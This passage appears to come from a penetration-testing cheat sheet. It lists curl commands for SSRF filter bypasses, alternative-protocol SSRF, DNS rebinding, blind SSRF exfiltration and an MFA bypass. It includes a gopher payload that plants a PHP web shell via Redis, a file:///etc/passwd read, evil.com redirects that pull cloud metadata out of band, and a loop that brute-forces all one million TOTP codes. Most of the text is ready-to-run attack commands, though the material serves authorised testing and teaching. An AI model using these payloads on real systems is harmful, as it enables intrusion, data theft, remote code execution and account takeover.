curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://[0:0:0:0:0:ffff:127.0.0.1]'
# IPv6 mapped
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://[::ffff:127.0.0.1]'
# Zero
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://0.0.0.0'
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://0'
# Redirect
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://evil.com/redirect-to-localhost'
# Short URL
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://127.1'
# DNS that resolves to 127.0.0.1
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://localtest.me'
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://127.0.0.1.nip.io'
# URL encoding
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://%31%32%37%2e%30%2e%30%2e%31'

# SSRF via alternative protocols
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=gopher://127.0.0.1:6379/_SET%20shell%20"<?php system($_GET[cmd]);?>"%0AQUIT'
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=dict://127.0.0.1:6379/SET:shell:phpshell'
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=file:///etc/passwd'
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=ftp://127.0.0.1'
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=ldap://127.0.0.1'
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=tftp://127.0.0.1'

# SSRF to internal services
# Redis (port 6379)
# Memcached (port 11211)
# Elasticsearch (port 9200)
# MongoDB (port 27017)
# Docker API (port 2375)
# Kubernetes API (port 6443/8443)
# Consul (port 8500)
# etcd (port 2379)

# SSRF via parsers
# PDF generation → <iframe src="http://169.254.169.254/">
# Image processing → SVG with <image href="http://169.254.169.254/">
# Webhook URLs → Point to internal service
# Import URL → CSV/XML import from internal URL
```

### 14.2 DNS Rebinding

```
CONCEPT:
1. Victim makes request to attacker-domain.com
2. DNS resolves to attacker's IP (passes validation)
3. TTL=0 on DNS
4. Next resolution → DNS points to 127.0.0.1
5. Request goes to internal service

CONDITIONS:
- Application resolves DNS, validates IP, then performs a new resolution
- Or: application caches DNS response with short TTL

TEST:
- Use DNS rebinding service (rbndr.us, rebind.network)
- Configure: first resolution → public IP, second → 127.0.0.1
- Send URL with rebinding domain
```

### 14.3 Blind SSRF

```bash
# When there is no visible response, use timing
# Internal (fast) vs External (slow)
# Open port (fast) vs Closed port (timeout)

# Exfiltration via Out-of-Band
# If system makes request but does not show response:
# Use redirector that chains to callback service
curl -x http://127.0.0.1:8080 -k '[URL]/fetch?url=http://evil.com/redirect?target=http://169.254.169.254/latest/meta-data/'
# evil.com captures data via redirect chain
```

---

## 🔑 FASE 15: ADVANCED AUTHENTICATION & SESSION

### 15.1 MFA/2FA Bypass

```bash
# Brute force TOTP code (6 digits = 1M combinations)
for code in $(seq -w 000000 999999); do
  curl -x http://127.0.0.1:8080 -k '[URL]/api/v1/verify-2fa' -X POST \
    -H 'Content-Type: application/json' \
    --data-raw "{\"code\":\"$code\"}" &
  # Limit concurrency
done
```
